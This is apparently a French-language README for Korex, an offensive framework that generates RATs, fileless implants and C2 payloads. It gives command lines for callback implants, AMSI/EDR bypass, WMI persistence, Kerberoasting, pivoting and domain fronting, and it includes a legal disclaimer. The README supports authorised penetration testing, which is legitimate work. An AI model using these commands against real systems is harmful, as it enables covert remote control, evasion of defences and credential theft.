<p align="center">
  <img src="https://raw.githubusercontent.com/Elfried002/KOREX/main/assets/banner.png" alt="Korex Banner" width="100%">
</p>

<p align="center">
  <img src="https://img.shields.io/badge/version-2.0-red?style=for-the-badge">
  <img src="https://img.shields.io/badge/Kali-Linux-blue?style=for-the-badge&logo=kali-linux">
  <img src="https://img.shields.io/badge/Parrot-OS-green?style=for-the-badge&logo=linux">
  <img src="https://img.shields.io/badge/Licence-French-purple?style=for-the-badge">
  <img src="https://img.shields.io/badge/CEHv13-Ready-orange?style=for-the-badge">
</p>

<h1 align="center">⚡ KOREX FRAMEWORK v2.0 ⚡</h1>
<h3 align="center">Advanced Security Operations Framework</h3>
<h4 align="center">"Korex ne remplace pas les outils établis ; il en organise l’exploitation."</h4>

<br>

<p align="center">
  <img src="https://raw.githubusercontent.com/Elfried002/KOREX/main/assets/demo.gif" alt="Korex Demo" width="80%">
</p>

---

## 📋 TABLE DES MATIÈRES

- [🎯 Présentation](#-présentation)
- [✨ Nouveautés v2.0](#-nouveautés-v20)
- [📦 Architecture Modulaire](#-architecture-modulaire)
- [🐀 Types de RATs Supportés](#-types-de-rats-supportés)
- [🚀 Installation](#-installation)
- [📖 Utilisation](#-utilisation)
- [💻 Mode Commande Unique](#-mode-commande-unique)
- [🔌 Intégrations](#-intégrations)
- [⚙️ Configuration](#️-configuration)
- [🧪 Tests & Laboratoires](#-tests--laboratoires)
- [🤝 Contribution](#-contribution)
- [⚠️ Avertissement Légal](#️-avertissement-légal)
- [📞 Contact](#-contact)


## 🎯 PRÉSENTATION

**Korex** est un framework offensif modulaire conçu pour **Kali Linux** et **Parrot Security OS**, spécialisé dans la génération de RATs (Remote Access Tools) et l'orchestration d'outils de cybersécurité existants.

Korex centralise et coordonne l'usage de plusieurs **outils offensifs reconnus**, en les intégrant dans une interface unique conçue pour simplifier le pilotage des opérations.
Le framework peut être utilisé de manière interactive ou via des commandes directes, selon les besoins opérationnels.


## ✨ NOUVEAUTÉS V2.0

## 🔌 **Intégrations C2**
- **Sliver** : Génération d'implants, gestion de sessions, beaconing
- **Mythic** : API REST, payloads personnalisables, callbacks
- **Covenant** : Grunts, listeners HTTP/HTTPS, tâches

## 🛡️ **Outils d'Évasion**
- **PEzor** : Obfuscation et packing de PE (unhook, syscalls, antidebug)
- **ScareCrow** : Générateur de payloads EDR bypass
- **AMSI.fail** : Bypass AMSI/WLDP/ETW en ligne

## 🔄 **Outils de Pivoting**
- **Chisel** : Tunnel TCP sur HTTP avec proxy SOCKS5
- **Ligolo-ng** : Pivoting avancé avec interface TUN
- **SOCKS Proxy** : Gestionnaire de proxy SOCKS4/SOCKS5

## 🔍 **Post-Exploitation Avancée**
- **BloodHound** : Collecte de données Active Directory
- **Rubeus** : Attaques Kerberos (kerberoast, asreproast, tickets)
- **Seatbelt** : Énumération Windows complète

## 🔐 **Modules OpSec**
- **Beacon Jitter** : Gestion avancée des intervalles (uniforme, gaussien, adaptatif)
- **Domain Fronting** : Masquage des communications via CDN
- **Encryption** : Chiffrement AES/RSA/Fernet
- **Key Rotation** : Rotation automatique des clés

## 📊 **Rapports Améliorés**
- Graphiques intégrés (barres, camemberts, courbes)
- Templates multiples (professionnel, exécutif, technique)
- Export PDF avec mise en page professionnelle

## 🐀 TYPES DE RATS SUPPORTÉS

## 🏚️ **RATs Traditionnels (User-mode)**

| Caractéristiques | Templates |
|------------------|-----------|
| ✅ Interface graphique de contrôle | **DarkComet** - RAT complet avec nombreuses features |
| ✅ Communication TCP simple | **njRAT** - Léger et stable |
| ✅ Peu d'obfuscation | **NanoCore** - Modulaire avec plugins |
| ✅ Binaire classique (.exe) | **QuasarRAT** - Open source et chiffré |

## 🏢 **RATs C2 Modernes**

| Framework | Caractéristiques |
|-----------|------------------|
| **Metasploit** | Payloads Meterpreter, AES + XOR |
| **Cobalt Strike** | Beacon, chiffrement AES256 + HMAC |
| **Sliver** | Implants multi-plateforme, WireGuard |
| **Mythic** | Agents cross-platform, AES256 + ECC |

## 🕳️ **RATs Fileless / Memory-Resident**

| Technique | Description |
|-----------|-------------|
| **PowerShell** | Exécution en mémoire, AMSI bypass |
| **WMI** | Persistance via Event Subscription |
| **Reflective DLL** | Injection DLL sans écrire sur disque |
| **.NET Assembly** | Load depuis la mémoire |
| **Office Macro** | VBA avec shellcode |


## 🚀 INSTALLATION

## Prérequis
- Kali Linux 2023+ ou Parrot OS 5.0+
- Python 3.8+
- 2 Go RAM minimum
- Connexion Internet

## Installation Automatique

# 1. Cloner le dépôt
git clone https://github.com/Elfried002/KOREX.git
cd KOREX

# 2. Rendre le script exécutable
chmod +x install.sh

# 3. Lancer l'installation (root requis)
sudo ./install.sh

# 4. Vérifier l'installation
korex --check-deps
korex --paths
korex --version

## Installation Manuelle

# 1. Copier les fichiers
sudo mkdir -p /usr/share/korex/{core,modules,utils,config,integrations,installers,opsec,reporting}
sudo cp -r * /usr/share/korex/

# 2. Créer l'environnement virtuel
cd /usr/share/korex
python3 -m venv venv
source venv/bin/activate
pip install -r requirements.txt

# 3. Installer les dépendances système
sudo apt update
sudo apt install nmap metasploit-framework rustscan masscan hydra medusa upx mono-complete

# 4. Créer le lien symbolique
sudo ln -s /usr/share/korex/korex.py /usr/local/bin/korex
sudo chmod +x /usr/local/bin/korex

# 5. Créer le répertoire de données
mkdir -p ~/korex_data/{payloads,reports,loot,temp,keys,charts}

## 📖 UTILISATION

Mode Interactif (par défaut)

`sudo` korex

# Navigation par numéros :

`01` ou `recon` → Reconnaissance

`02` ou `payload` → Payload Factory

`03` ou `traditional` → RATs Traditionnels

`04` ou `modern` → RATs C2 Modernes

`05` ou `fileless` → RATs Fileless

`06` ou `c2` → C2 Controller

`07` ou `sessions` → Session Aggregator

`08` ou `exploit` → Exploitation

`09` ou `postex` → Post-Exploitation

`10` ou `report` → Report Engine

`11` ou `sliver` → Intégration Sliver

`12` ou `mythic` → Intégration Mythic

`13` ou `covenant` → Intégration Covenant

`14` ou `evasion` → Outils d'évasion

`15` ou `pivoting` → Pivoting

`16` ou `postex-adv` → Post-Ex avancé

`17` ou `opsec` → Modules OpSec

`98` ou `help` → Aide

`99` ou `exit` → Quitter

## 💻 MODE COMMANDE UNIQUE

# Reconnaissance

korex recon --target 192.168.1.0/24 --quick
korex recon --target 10.0.0.1 --ports 80,443
korex recon --target example.com --os-detection
RATs Traditionnels

# DarkComet style
korex traditional --template darkcomet --lhost 10.0.0.1 --lport 5555

# njRAT style avec persistence
korex traditional --template njrat --lhost 10.0.0.1 --lport 5556 --persist registry

# QuasarRAT style
korex traditional --template quasar --lhost 10.0.0.1 --lport 5557

RATs C2 Modernes

# Metasploit avec beaconing
korex modern --framework metasploit --lhost 10.0.0.1 --lport 443 --beacon --sleep 5 --jitter 20

# Sliver implant
korex sliver --generate --os windows --lhost 10.0.0.1 --lport 8443

# Mythic payload
korex mythic --generate --payload-type poseidon --lhost 10.0.0.1 --lport 8080
RATs Fileless

# PowerShell avec AMSI bypass
korex fileless --technique powershell --lhost 10.0.0.1 --lport 8080 --amsi-bypass

# WMI persistence
korex fileless --technique wmi --lhost 10.0.0.1 --lport 8081

# Office Macro
korex fileless --technique macro --lhost 10.0.0.1 --lport 8082

C2 Controller

korex c2 --list
korex c2 --start metasploit --lport 4444
korex c2 --stop MSF-01
Sessions

korex sessions --list
korex sessions --interact MSF-01
korex sessions --interact SLV-123 --command "whoami"
korex sessions --upload /tmp/script.ps1:C:\\Windows\\Temp\\
korex sessions --kill all

# Intégrations C2

# Sliver

# Générer un implant
korex sliver --generate --os windows --lhost 10.0.0.1 --lport 4444

# Lister les sessions
korex sliver --list-sessions

# Interagir avec une session
korex sliver --interact 123456 --command whoami

# Mythic

# S'authentifier
korex mythic --auth --username admin --password pass

# Générer un payload
korex mythic --generate --payload-type poseidon --lhost 10.0.0.1 --lport 443

# Lister les callbacks
korex mythic --list-callbacks
Covenant

# S'authentifier
korex covenant --auth --username korex --password korex123

# Créer un listener
korex covenant --create-listener --port 443

# Lister les grunts
korex covenant --list-grunts
Outils d'Évasion
AMSI.fail

# Générer un bypass AMSI
korex amsifail --bypass amsi --technique reflection

# Bypass combiné (AMSI + WLDP + ETW)
korex amsifail --bypass combined --format csharp
PEzor

# Obfusquer un exécutable
korex pezor --input payload.exe --output obfuscated.exe --techniques unhook,syscalls
ScareCrow

# Générer un binaire
korex scarecrow --type binary --lhost 10.0.0.1 --lport 4444 --domain microsoft.com
Outils de Pivoting
Chisel

# Démarrer le serveur
korex chisel --server --port 8080

# Générer commande client
korex chisel --client --server-ip 10.0.0.1 --port 8080
Ligolo-ng

# Démarrer le proxy
korex ligolo --proxy --port 11601

# Générer un agent
korex ligolo --agent --os windows

# Ajouter une route
korex ligolo --route 192.168.1.0/24
Post-Exploitation Avancée
BloodHound

# Collecte via SharpHound
korex bloodhound --sharphound --session MSF-01

# Collecte via BloodHound.py
korex bloodhound --python --domain example.com --username user --password pass
Rubeus

# Kerberoast
korex rubeus --kerberoast --session MSF-01

# AS-REP Roast
korex rubeus --asreproast --session MSF-01

# Dump tickets
korex rubeus --dump-tickets --session MSF-01
Seatbelt

# Énumération système
korex seatbelt --command SystemInfo --session MSF-01

# Groupe sécurité
korex seatbelt --group security --session MSF-01
Modules OpSec
Beacon Jitter

# Générer un intervalle
korex jitter --generate --beacon-id test

# Voir configuration
korex jitter --config

# Modifier paramètres
korex jitter --set base_interval=60 jitter_percent=20
Domain Fronting

# Tester un fronting
korex fronting --test --front cloudfront.net --target google.com

# Trouver fronting fonctionnel
korex fronting --find --target microsoft.com
Encryption

# Générer une clé
korex encrypt --generate-key

# Chiffrer des données
korex encrypt --encrypt --data "secret message"

# Déchiffrer
korex encrypt --decrypt --data <encrypted> --key sym_123
Key Rotation
bash
# Statut du service
korex rotate --status

# Démarrer la rotation
korex rotate --start

# Effectuer une rotation manuelle
korex rotate --rotate
Rapports

# Rapport HTML
korex report --format html --output rapport.html --collect

# Rapport PDF professionnel
korex report --format pdf --output rapport.pdf --template professional

# Rapport exécutif
korex report --format pdf --output executive.pdf --template executive
Aide

korex help                 
korex help sliver          
korex help evasion         
korex --check-deps         
korex --version            
korex --paths              
korex --info               
korex --update             

## 🔌 INTÉGRATIONS

# C2 Frameworks

|Framework|	Statut|	Fonctionnalités|
|Sliver|	✅ Intégré|	Génération d'implants, sessions, beaconing|
|Mythic|	✅ Intégré|	API REST, payloads, callbacks|
|Covenant|	✅ Intégré|	Grunts, listeners, launchers|

# Outils d'Évasion

|Outil|	Statut|	Description|
|PEzor|	✅ Intégré|	Obfuscation de PE|
|ScareCrow|	✅ Intégré|	Générateur EDR bypass|
|AMSI.fail|	✅ Intégré|	Bypass AMSI/WLDP/ETW|

# Outils de Pivoting

|Outil|	Statut|	Description|
|Chisel|	✅ Intégré|	Tunnel TCP sur HTTP|
|Ligolo-ng|	✅ Intégré|	Pivoting avec interface TUN|

# Post-Exploitation Avancée

|Outil|	Statut|	Description|
|BloodHound|	✅ Intégré|	Collecte AD|
|Rubeus|	✅ Intégré|	Attaques Kerberos|
|Seatbelt|	✅ Intégré|	Énumération Windows|

# Modules OpSec

|Module|	Statut|	Description|
|Beacon Jitter|	✅ Intégré|	Gestion avancée des intervalles|
|Domain Fronting|	✅ Intégré|	Masquage via CDN|
|Encryption|	✅ Intégré|	Chiffrement AES/RSA|
|Key Rotation	|✅ Intégré|	Rotation automatique|

## ⚙️ CONFIGURATION

# Fichiers de configuration

Globale : /etc/korex/korex.conf

Utilisateur : ~/.korex/config.conf

Chemins des outils : /usr/share/korex/config/tools_paths.json

Base de données d'aide : /usr/share/korex/config/help_database.json

# Exemple de configuration

ini
[GENERAL]
VERSION = 2.0
LANGUAGE = fr
COLORS = true
LOG_LEVEL = INFO

[PATHS]
PAYLOAD_DIR = /home/user/korex_data/payloads
REPORT_DIR = /home/user/korex_data/reports
LOOT_DIR = /home/user/korex_data/loot

[SLIVER]
SERVER_HOST = 0.0.0.0
SERVER_PORT = 31337
DEFAULT_OS = windows

[BEACON_JITTER]
BASE_INTERVAL = 60
JITTER_PERCENT = 20
STRATEGY = uniform

[ENCRYPTION]
SYMMETRIC_ALGO = fernet
ASYMMETRIC_ALGO = rsa_oaep
KEY_SIZE = 2048

## 🧪 TESTS & LABORATOIRES

# Environnements supportés

|OS|	Statut|
|Kali Linux 2023+|	✅ Full support|
|Parrot OS 5.0+|	✅ Full support|
|Ubuntu/Debian|	⚠️ Partiel|
|Windows (WSL)|	❌ Non supporté|
|macOS|	❌ Non supporté|

Plateformes recommandées

✅ HackTheBox

✅ TryHackMe

✅ Proving Grounds

✅ VulnHub

✅ Laboratoires personnels

✅ Missions de pentest avec contrat


# Aide intégrée
korex help
korex help sliver
korex help evasion
korex help pivoting

# Vérification
korex --check-deps
korex --version
korex --paths
korex --info

# Mise à jour
korex --update

## 🤝 CONTRIBUTION
Les contributions sont les bienvenues ! Voici comment contribuer :

Fork le projet

Créer une branche (git checkout -b feature/amazing-feature)

Commit vos changements (git commit -m 'Add amazing feature')

Push (git push origin feature/amazing-feature)

Ouvrir une Pull Request

Règles de contribution
Code commenté en français ou anglais

Respecter la structure existante

Tester sur Kali Linux

Documenter les nouvelles fonctionnalités

Mettre à jour les fichiers de configuration

## ⚠️ AVERTISSEMENT LÉGAL

Korex est un outil de cybersécurité destiné à des fins éducatives et professionnelles dans un cadre légal.

L'utilisation de ce logiciel pour accéder à des systèmes sans autorisation explicite est ILLÉGALE et peut entraîner des poursuites pénales.

Usage autorisé
✅ Vos propres systèmes
✅ Environnements de test avec autorisation
✅ Missions de pentest avec contrat écrit
✅ Laboratoires d'apprentissage (CTF, HackTheBox, etc.)

Usage interdit
❌ Accès non autorisé à des systèmes
❌ Vol de données
❌ Perturbation de services
❌ Activités malveillantes

Les auteurs déclinent toute responsabilité en cas d'utilisation abusive.

## 📞 CONTACT
Auteur : ELFried YOBOUET

GitHub : @Elfried002

Email : elfriedyobouet@gmail.com


## 🙏 REMERCIEMENTS

L'équipe Metasploit

Les développeurs de Empire

La communauté Kali Linux

Les créateurs de Sliver, Mythic, Covenant

Les développeurs de PEzor, ScareCrow

Les contributeurs de BloodHound, Rubeus, Seatbelt

Tous les testeurs et beta-users

## 📊 STATISTIQUES

<p align="center"> <img src="https://img.shields.io/github/stars/Elfried002/KOREX?style=social"> <img src="https://img.shields.io/github/forks/Elfried002/KOREX?style=social"> <img src="https://img.shields.io/github/watchers/Elfried002/KOREX?style=social"> <img src="https://img.shields.io/github/contributors/Elfried002/KOREX"> <img src="https://img.shields.io/github/last-commit/Elfried002/KOREX"> </p>
<p align="center"> <img src="https://raw.githubusercontent.com/Elfried002/KOREX/main/assets/footer.png" alt="Korex Footer" width="100%"> </p><p align="center"> <strong>Korex – "The Core of Advanced Security Operations"</strong> 🔥 <br> © 2026 ELFried YOBOUET - Tous droits réservés </p><p align="center"> <a href="#-présentation">Haut de page</a> • <a href="https://github.com/Elfried002/KOREX">GitHub</a> • <a href="https://github.com/Elfried002/KOREX/issues">Issues</a> • <a href="https://github.com/Elfried002/KOREX/wiki">Wiki</a> </p> 